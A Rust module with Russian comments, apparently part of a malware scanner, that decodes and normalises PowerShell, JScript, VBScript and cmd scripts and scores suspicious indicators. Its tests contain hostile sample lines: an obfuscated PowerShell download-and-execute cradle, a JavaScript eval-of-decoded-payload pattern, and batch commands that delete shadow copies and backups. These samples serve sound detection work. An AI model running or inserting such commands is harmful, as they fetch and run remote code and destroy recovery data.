//! Эвристики скриптов: PowerShell, JScript, VBScript, cmd.
//!
//! Признаки и их сочетания — данные в `rules/default.toml` (`[scripts]`).
//! Перед проверкой текст декодируется (UTF-16 с BOM и без, UTF-8) и
//! нормализуется, чтобы простое экранирование и склейка строк не прятали
//! `DownloadString` и `Invoke-Expression`. Идея таблицы весов с
//! сочетаниями — из wenle-edr (MIT), реализация своя; у wenle-edr
//! `.ps1` в UTF-16 проходил мимо эвристик, здесь он декодируется.

use crate::scan::RuleMatch;
use smoky_core::rules::ScriptRules;
use std::collections::BTreeSet;

/// Сколько текста скрипта проверять.
const MAX_TEXT: usize = 4 * 1024 * 1024;

/// Это скрипт по расширению имени.
pub fn is_script(name: &str, rules: &ScriptRules) -> bool {
    name.rsplit_once('.')
        .is_some_and(|(_, ext)| rules.extensions.iter().any(|e| e.eq_ignore_ascii_case(ext)))
}

/// Байты → текст: BOM UTF-16 LE/BE и UTF-8; без BOM — UTF-16 LE, если в
/// начале каждый второй байт нулевой (так сохраняет PowerShell 5).
pub fn decode(data: &[u8]) -> String {
    let data = &data[..data.len().min(MAX_TEXT)];
    let utf16 = |bytes: &[u8], le: bool| {
        let units: Vec<u16> = bytes
            .chunks_exact(2)
            .map(|c| {
                if le {
                    u16::from_le_bytes([c[0], c[1]])
                } else {
                    u16::from_be_bytes([c[0], c[1]])
                }
            })
            .collect();
        String::from_utf16_lossy(&units)
    };
    if let Some(rest) = data.strip_prefix(&[0xff, 0xfe]) {
        return utf16(rest, true);
    }
    if let Some(rest) = data.strip_prefix(&[0xfe, 0xff]) {
        return utf16(rest, false);
    }
    if let Some(rest) = data.strip_prefix(&[0xef, 0xbb, 0xbf]) {
        return String::from_utf8_lossy(rest).into_owned();
    }
    let head = &data[..data.len().min(512)];
    let odd_zeros = head.iter().skip(1).step_by(2).filter(|&&b| b == 0).count();
    if head.len() >= 8 && odd_zeros * 10 >= head.len() / 2 * 9 {
        return utf16(data, true);
    }
    String::from_utf8_lossy(data).into_owned()
}

/// Нормализовать: нижний регистр, без `` ` `` и `^`, строки `'a'+'b'`,
/// `"a"+"b"`, `"a" & "b"` склеены.
pub fn normalize(text: &str) -> String {
    let lower: String = text
        .chars()
        .filter(|&c| c != '`' && c != '^')
        .flat_map(char::to_lowercase)
        .collect();
    let b = lower.as_bytes();
    let mut out = String::with_capacity(lower.len());
    let mut i = 0;
    while i < b.len() {
        let c = b[i];
        if c == b'\'' || c == b'"' {
            // Закрывающая кавычка, пробелы, + или &, пробелы, та же кавычка
            let mut j = i + 1;
            while j < b.len() && b[j] == b' ' {
                j += 1;
            }
            if j < b.len() && (b[j] == b'+' || b[j] == b'&') {
                let mut k = j + 1;
                while k < b.len() && b[k] == b' ' {
                    k += 1;
                }
                if k < b.len() && b[k] == c {
                    i = k + 1;
                    continue;
                }
            }
        }
        // Байты UTF-8 копируем как есть: границы символов не рвём, потому
        // что пропускаем только ASCII
        let start = i;
        i += 1;
        while i < b.len() && (b[i] & 0xc0) == 0x80 {
            i += 1;
        }
        out.push_str(&lower[start..i]);
    }
    out
}

/// Признаки и сочетания, найденные в скрипте: (id, причина, MITRE, оценка).
pub fn indicators(data: &[u8], rules: &ScriptRules) -> Vec<(String, String, String, u32)> {
    let text = normalize(&decode(data));
    let mut found: Vec<(String, String, String, u32)> = rules
        .indicators
        .iter()
        .filter(|i| i.pattern.is_match(&text))
        .map(|i| (i.id.clone(), i.reason.clone(), i.mitre.clone(), i.score))
        .collect();
    let ids: BTreeSet<String> = found.iter().map(|f| f.0.clone()).collect();
    for c in &rules.combos {
        let all = c.all.iter().all(|id| ids.contains(id));
        let any = c.any.is_empty() || c.any.iter().any(|id| ids.contains(id));
        if all && any {
            found.push((c.id.clone(), c.reason.clone(), c.mitre.clone(), c.score));
        }
    }
    found
}

/// Сильнейший признак плюс половина остальных, не выше потолка.
pub fn score(found: &[(String, String, String, u32)], rules: &ScriptRules) -> u32 {
    let mut s: Vec<u32> = found.iter().map(|f| f.3).collect();
    s.sort_unstable_by(|a, b| b.cmp(a));
    let total = match s.split_first() {
        Some((top, rest)) => top + rest.iter().sum::<u32>() / 2,
        None => 0,
    };
    total.min(rules.max_score)
}

/// Совпадение для отчёта, если признаки набрали порог.
pub fn heuristic_match(data: &[u8], rules: &ScriptRules, location: &str) -> Option<RuleMatch> {
    let found = indicators(data, rules);
    let score = score(&found, rules);
    if found.is_empty() || score < rules.report_score {
        return None;
    }
    let mitre: BTreeSet<&str> = found.iter().map(|f| f.2.as_str()).collect();
    Some(RuleMatch {
        rule: "SMOKY_Script_Heuristics".into(),
        namespace: "smoky-heuristics".into(),
        description: found
            .iter()
            .map(|f| f.1.as_str())
            .collect::<Vec<_>>()
            .join("; "),
        author: "smoky".into(),
        score: i64::from(score),
        reference: format!(
            "MITRE ATT&CK {}",
            mitre.into_iter().collect::<Vec<_>>().join(", ")
        ),
        location: location.to_string(),
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rules() -> ScriptRules {
        smoky_core::Rules::builtin().scripts
    }

    fn ids(src: &[u8]) -> Vec<String> {
        indicators(src, &rules()).into_iter().map(|f| f.0).collect()
    }

    #[test]
    fn decodes_utf16_and_normalizes() {
        let s = "IEX (New-Object Net.WebClient).DownloadString('http://x.test/a')";
        let mut le: Vec<u8> = s.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        assert_eq!(decode(&le), s, "UTF-16 LE without BOM");
        le.splice(0..0, [0xff, 0xfe]);
        assert_eq!(decode(&le), s);
        let be: Vec<u8> = [0xfe, 0xff]
            .into_iter()
            .chain(s.encode_utf16().flat_map(|u| u.to_be_bytes()))
            .collect();
        assert_eq!(decode(&be), s);
        assert_eq!(
            normalize("I`E`X ('Down'+'loadStr' + 'ing') \"a\" & \"b\" ^p^i^n^g Привет"),
            "iex ('downloadstring') \"ab\" ping привет"
        );
    }

    #[test]
    fn cradle_is_reported_but_never_alert() {
        let src =
            b"$c = New-Object Net.WebClient; I`E`X $c.('Down'+'loadString')('http://x.test/p.ps1')";
        let found = ids(src);
        assert!(found.contains(&"download_exec".to_string()), "{found:?}");
        let m = heuristic_match(src, &rules(), "").unwrap();
        assert!(m.score >= 50 && m.score < 80, "{}", m.score);
        assert!(m.reference.contains("T1059.001"));

        assert!(ids(b"var p='...'; eval(atob(p));").contains(&"js_eval_decoded".to_string()));

        let ransom = b"vssadmin.exe Delete Shadows /All /Quiet\r\nbcdedit /set {default} recoveryenabled No\r\nwbadmin delete catalog -quiet";
        let m = heuristic_match(ransom, &rules(), "x.bat").unwrap();
        assert_eq!(m.location, "x.bat");
        assert!(m.score < 80);
    }

    #[test]
    fn ordinary_scripts_stay_quiet() {
        let quiet: [&[u8]; 4] = [
            b"Get-ChildItem C:\\Logs | Where-Object { $_.Length -gt 1MB } | Remove-Item",
            b"@echo off\r\ncd /d %~dp0\r\nstart \"\" app.exe\r\n",
            b"Invoke-WebRequest https://example.test/tool.zip -OutFile tool.zip\r\nExpand-Archive tool.zip\r\nStart-Process .\\tool\\setup.exe",
            b"var sh = new ActiveXObject('WScript.Shell'); sh.Run('notepad.exe', 1);",
        ];
        // Обычный JS: eval, atob и RegExp.exec по отдельности не признаки
        assert!(ids(b"var x = eval(code); var y = atob(s); /a/.exec(t); f.run(a, 0);").is_empty());
        for q in quiet {
            assert!(
                heuristic_match(q, &rules(), "").is_none(),
                "{}",
                String::from_utf8_lossy(q)
            );
        }
    }

    #[test]
    fn script_extensions() {
        assert!(is_script("a.PS1", &rules()));
        assert!(is_script("dir/x.vbs", &rules()));
        assert!(!is_script("x.exe", &rules()));
        assert!(!is_script("ps1", &rules()));
    }
}
